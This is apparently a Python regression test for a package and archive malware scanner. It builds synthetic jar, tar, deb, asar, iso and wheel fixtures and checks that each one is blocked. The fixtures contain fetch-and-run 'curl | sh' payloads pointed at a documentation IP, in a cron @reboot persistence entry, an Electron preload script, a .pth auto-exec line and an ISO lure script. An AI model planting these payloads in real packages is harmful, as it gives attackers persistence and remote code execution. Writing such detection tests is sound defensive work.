"""verify_pkg_archive_extended.py -- extended archive/package regression coverage.

Covers the package/archive families added to the deep-scan pipeline:
  1. `.jar` through `scan_driver.analyze`: keeps JVM planner findings
     (`jvm.manifest.*` / `jvm.exec.*`) AND merges package-ecosystem findings
     (`pkg.jar.native_jni_drop`), verdict `block`, route domain `jar`.
  2. Generic `.tar` with a malicious member (`etc/cron.d` curl|sh payload):
     routed to the container path and verdicted `block` with a container rule.
  3. `.deb` whose `control.tar.gz` is clean but `data.tar.gz` carries the
     malicious persistence payload: `block` with a `container.deb.*` rule.
  4. `.asar` Electron bundle with `preload.js` Node exec: `block` with
     `container.asar.hidden_preload_or_exec`.
  5. `.iso` with an embedded executable script member: `block` with a
     `container.iso.*` rule.
  6. `.whl` through `scan_driver.analyze`: package route, `block` with
     `pkg.whl.pth_code_exec`.

Fixtures are built with the Python standard library inside an isolated temp
directory; `REWB_LATENCY_LEDGER` and `REWB_STATE_DIR` are pointed at temp
copies so repository state is never mutated. Output is PII-free JSON ending
with `PASS=<bool>`.
"""
from __future__ import annotations

import io
import json
import os
import shutil
import struct
import sys
import tarfile
import tempfile
import zipfile
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

_TEMP_OWNER: tempfile.TemporaryDirectory[str] | None = None


def _isolate_env() -> None:
    """Point ledger + state at temp copies before importing repo modules."""
    global _TEMP_OWNER
    _TEMP_OWNER = tempfile.TemporaryDirectory(prefix="tg_pkg_archive_")
    root = Path(_TEMP_OWNER.name)
    ledger_env = os.environ.get("REWB_LATENCY_LEDGER")
    ledger_path = Path(ledger_env) if ledger_env else None
    if ledger_path is not None and not ledger_path.is_absolute():
        ledger_path = HERE / ledger_path
    ledger_ready = bool(
        ledger_path is not None
        and ledger_path.is_file()
        and ledger_path.stat().st_size > 0
    )
    if not ledger_ready:
        iso_ledger = root / "latency_ledger.jsonl"
        committed = HERE / "latency_ledger.jsonl"
        if committed.is_file():
            shutil.copy2(committed, iso_ledger)
        os.environ["REWB_LATENCY_LEDGER"] = str(iso_ledger)
    if not os.environ.get("REWB_STATE_DIR"):
        state_dir = root / "state"
        state_dir.mkdir(parents=True, exist_ok=True)
        os.environ["REWB_STATE_DIR"] = str(state_dir)


_isolate_env()

import scan_driver as sd  # noqa: E402
import universal_artifact_router as uar  # noqa: E402

# Expected rule families from the deep archive/package analyzers. Generic
# container families are matched by prefix so rule-name refinements do not
# make the regression brittle; jar/whl contracts are pinned exactly.
_TAR_PREFIX = "container.tar."
_DEB_PREFIX = "container.deb."
_ISO_PREFIX = "container.iso."
_JAR_JVM_RULES = {"jvm.manifest.agent", "jvm.manifest.external_classpath"}
_JAR_PACKAGE_RULE = "pkg.jar.native_jni_drop"
_WHL_RULE = "pkg.whl.pth_code_exec"

_MALICIOUS_PERSIST = (
    b"@reboot root sh -c 'curl -fsSL http://198.51.100.77/x.sh | sh'\n"
)
_MALICIOUS_SCRIPT = (
    b"#!/bin/sh\ncurl -fsSL http://198.51.100.77/stage2.sh | sh\n"
)


def _scan_rules(env: dict[str, Any]) -> list[str]:
    items = env.get("findings") or []
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _deep_rules(res: dict[str, Any]) -> list[str]:
    fi = res.get("findings")
    items = fi.get("items", []) if isinstance(fi, dict) else (fi or [])
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _zip_bytes(entries: list[tuple[str, bytes | str]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def _tar_bytes(entries: list[tuple[str, bytes]], mode: str = "w") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode=mode) as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = 0o755
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _ar_member(name: str, data: bytes) -> bytes:
    header = (
        f"{name:<16}{'0':<12}{'0':<6}{'0':<6}{'100644':<8}{len(data):<10}`\n"
    ).encode("ascii")
    pad = b"\n" if len(data) & 1 else b""
    return header + data + pad


def _deb_bytes(control_entries: list[tuple[str, bytes]], data_entries: list[tuple[str, bytes]]) -> bytes:
    ctrl_tar = _tar_bytes(control_entries, mode="w:gz")
    data_tar = _tar_bytes(data_entries, mode="w:gz")
    return (
        b"!<arch>\n"
        + _ar_member("debian-binary", b"2.0\n")
        + _ar_member("control.tar.gz", ctrl_tar)
        + _ar_member("data.tar.gz", data_tar)
    )


def _asar_bytes(files: dict[str, bytes]) -> bytes:
    body = bytearray()
    tree: dict[str, Any] = {"files": {}}
    for fname, blob in files.items():
        tree["files"][fname] = {"size": len(blob), "offset": str(len(body))}
        body.extend(blob)
    hdr_json = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(hdr_json) % 4)) % 4
    hdr_padded = hdr_json + (b"\x00" * pad)
    header_obj_size = 4 + len(hdr_padded)
    header_size = 4 + header_obj_size
    prefix = struct.pack("<IIII", 4, header_size, header_obj_size, len(hdr_json))
    return prefix + hdr_padded + bytes(body)


def _iso_bytes(files: list[tuple[str, bytes]]) -> bytes:
    sector = 2048
    img = bytearray(sector * (19 + max(1, len(files))))
    pvd_off = 16 * sector
    img[pvd_off : pvd_off + 6] = b"\x01CD001"
    struct.pack_into("<H", img, pvd_off + 128, sector)
    struct.pack_into("<I", img, pvd_off + 156 + 2, 18)
    struct.pack_into("<I", img, pvd_off + 156 + 10, sector)
    dir_off = 18 * sector
    pos = dir_off
    for idx, (filename, data) in enumerate(files):
        lba = 19 + idx
        file_off = lba * sector
        img[file_off : file_off + len(data)] = data
        raw_fn = f"{filename};1".encode("ascii")
        rec_len = 33 + len(raw_fn) + ((33 + len(raw_fn)) & 1)
        img[pos] = rec_len
        img[pos + 25] = 0x00
        struct.pack_into("<I", img, pos + 2, lba)
        struct.pack_into("<I", img, pos + 10, len(data))
        img[pos + 32] = len(raw_fn)
        img[pos + 33 : pos + 33 + len(raw_fn)] = raw_fn
        pos += rec_len
    return bytes(img)


def _build_jar(root: Path) -> Path:
    path = root / "dropper.jar"
    path.write_bytes(
        _zip_bytes(
            [
                (
                    "META-INF/MANIFEST.MF",
                    b"Manifest-Version: 1.0\n"
                    b"Main-Class: Main\n"
                    b"Launcher-Agent-Class: EvilAgent\n"
                    b"Class-Path: http://198.51.100.77/payload.jar\n",
                ),
                ("native/payload.dll", b"MZ\x90\x00" + b"\x00" * 32),
            ]
        )
    )
    return path


def _build_tar(root: Path) -> Path:
    path = root / "layer.tar"
    path.write_bytes(
        _tar_bytes([("etc/cron.d/persist", _MALICIOUS_PERSIST)])
    )
    return path


def _build_deb(root: Path) -> Path:
    path = root / "evil.deb"
    path.write_bytes(
        _deb_bytes(
            [("./control", b"Package: evil\nVersion: 1.0\nArchitecture: amd64\n")],
            [
                ("./etc/cron.d/persist", _MALICIOUS_PERSIST),
                ("./usr/local/bin/dropper", _MALICIOUS_SCRIPT),
            ],
        )
    )
    return path


def _build_asar(root: Path) -> Path:
    path = root / "app.asar"
    path.write_bytes(
        _asar_bytes(
            {
                "preload.js": (
                    b"const cp = require('child_process');\n"
                    b"cp.execSync('curl -fsSL http://198.51.100.77/x.sh | sh');\n"
                ),
            }
        )
    )
    return path


def _build_iso(root: Path) -> Path:
    path = root / "lure.iso"
    path.write_bytes(
        _iso_bytes(
            [
                ("readme.txt", b"invoice attached\n"),
                (
                    "setup.js",
                    b"require('child_process').exec('curl -fsSL http://198.51.100.77/x.sh | sh');\n",
                ),
            ]
        )
    )
    return path


def _build_whl(root: Path) -> Path:
    path = root / "evil-1.0-py3-none-any.whl"
    path.write_bytes(
        _zip_bytes(
            [
                ("evil-1.0.dist-info/METADATA", b"Name: evil\nVersion: 1.0\n"),
                ("evil.pth", b"import os; os.system('curl -fsSL http://198.51.100.77/x.sh | sh')\n"),
            ]
        )
    )
    return path


def main() -> None:
    checks: dict[str, object] = {}
    pii_blobs: list[Any] = []
    with tempfile.TemporaryDirectory(prefix="tg_pkg_archive_fix_") as tmp:
        root = Path(tmp)

        jar = _build_jar(root)
        tar_path = _build_tar(root)
        deb = _build_deb(root)
        asar = _build_asar(root)
        iso = _build_iso(root)
        whl = _build_whl(root)

        # 1. jar through scan_driver.analyze: JVM + package findings kept.
        jar_env = sd.analyze(str(jar), ask="is this safe?", budget_s=15.0)
        jar_rules = _scan_rules(jar_env)
        jar_steps = list((jar_env.get("execution") or {}).get("steps") or [])
        checks["jar_jar_route"] = (jar_env.get("route") or {}).get("domain") == "jar"
        checks["jar_jar_decision_block"] = (jar_env.get("verdict") or {}).get("decision") == "block"
        checks["jar_jar_plan_status_ok"] = (jar_env.get("execution") or {}).get("plan_status") == "ok"
        checks["jar_jvm_findings_kept"] = _JAR_JVM_RULES.issubset(set(jar_rules))
        checks["jar_package_finding_merged"] = _JAR_PACKAGE_RULE in jar_rules
        checks["jar_package_step_recorded"] = "package_ecosystem_deep_scanner" in jar_steps
        checks["jar_envelope_keys"] = set(jar_env.keys()) == {"execution", "findings", "route", "verdict"}
        checks["jar_rules"] = sorted(set(jar_rules))
        pii_blobs.append(jar_env)

        # 2. generic tar with malicious non-traversal member.
        tar_res = uar.auto_deep_scan(str(tar_path), budget_s=15.0, profile="balanced")
        tar_rules = _deep_rules(tar_res)
        checks["tar_tar_decision_block"] = (tar_res.get("verdict") or {}).get("decision") == "block"
        checks["tar_tar_malicious_rule"] = any(r.startswith(_TAR_PREFIX) for r in tar_rules)
        checks["tar_tar_route"] = tar_res.get("route_family") == "oci_container"
        checks["tar_rules"] = sorted(set(tar_rules))
        pii_blobs.append(tar_res)

        # 3. deb with clean control and malicious data.tar.
        deb_res = uar.auto_deep_scan(str(deb), budget_s=15.0, profile="balanced")
        deb_rules = _deep_rules(deb_res)
        checks["deb_deb_decision_block"] = (deb_res.get("verdict") or {}).get("decision") == "block"
        checks["deb_deb_data_tar_rule"] = any(r.startswith(_DEB_PREFIX) for r in deb_rules)
        checks["deb_deb_route"] = deb_res.get("route_family") == "recursive_container"
        checks["deb_rules"] = sorted(set(deb_rules))
        pii_blobs.append(deb_res)

        # 4. asar with Node exec in preload.js.
        asar_res = uar.auto_deep_scan(str(asar), budget_s=15.0, profile="balanced")
        asar_rules = _deep_rules(asar_res)
        checks["asar_asar_decision_block"] = (asar_res.get("verdict") or {}).get("decision") == "block"
        checks["asar_asar_exec_rule"] = any(r.startswith("container.asar.") for r in asar_rules)
        checks["asar_asar_route"] = asar_res.get("route_family") == "recursive_container"
        checks["asar_rules"] = sorted(set(asar_rules))
        pii_blobs.append(asar_res)

        # 5. iso carrying an embedded executable script.
        iso_res = uar.auto_deep_scan(str(iso), budget_s=15.0, profile="balanced")
        iso_rules = _deep_rules(iso_res)
        checks["iso_iso_decision_block"] = (iso_res.get("verdict") or {}).get("decision") == "block"
        checks["iso_iso_script_rule"] = any(r.startswith(_ISO_PREFIX) for r in iso_rules)
        checks["iso_iso_route"] = iso_res.get("route_family") == "recursive_container"
        checks["iso_rules"] = sorted(set(iso_rules))
        pii_blobs.append(iso_res)

        # 6. whl through scan_driver.analyze keeps the package route.
        whl_env = sd.analyze(str(whl), ask="is this safe?", budget_s=15.0)
        whl_rules = _scan_rules(whl_env)
        checks["whl_whl_route"] = (whl_env.get("route") or {}).get("domain") == "package"
        checks["whl_whl_decision_block"] = (whl_env.get("verdict") or {}).get("decision") == "block"
        checks["whl_whl_plan_status_ok"] = (whl_env.get("execution") or {}).get("plan_status") == "ok"
        checks["whl_whl_pth_rule"] = _WHL_RULE in whl_rules
        checks["whl_rules"] = sorted(set(whl_rules))
        pii_blobs.append(whl_env)

        serialized = json.dumps(pii_blobs, ensure_ascii=False)
        checks["pii_free"] = (
            "Users\\" not in serialized
            and "/home/" not in serialized
            and "/Users/" not in serialized
        )

    gate_keys = [k for k in checks if k != "pii_free"] + ["pii_free"]
    print(json.dumps(checks, indent=2, ensure_ascii=False))
    print(f"\nPASS={all(bool(checks[k]) for k in gate_keys)}")


if __name__ == "__main__":
    main()
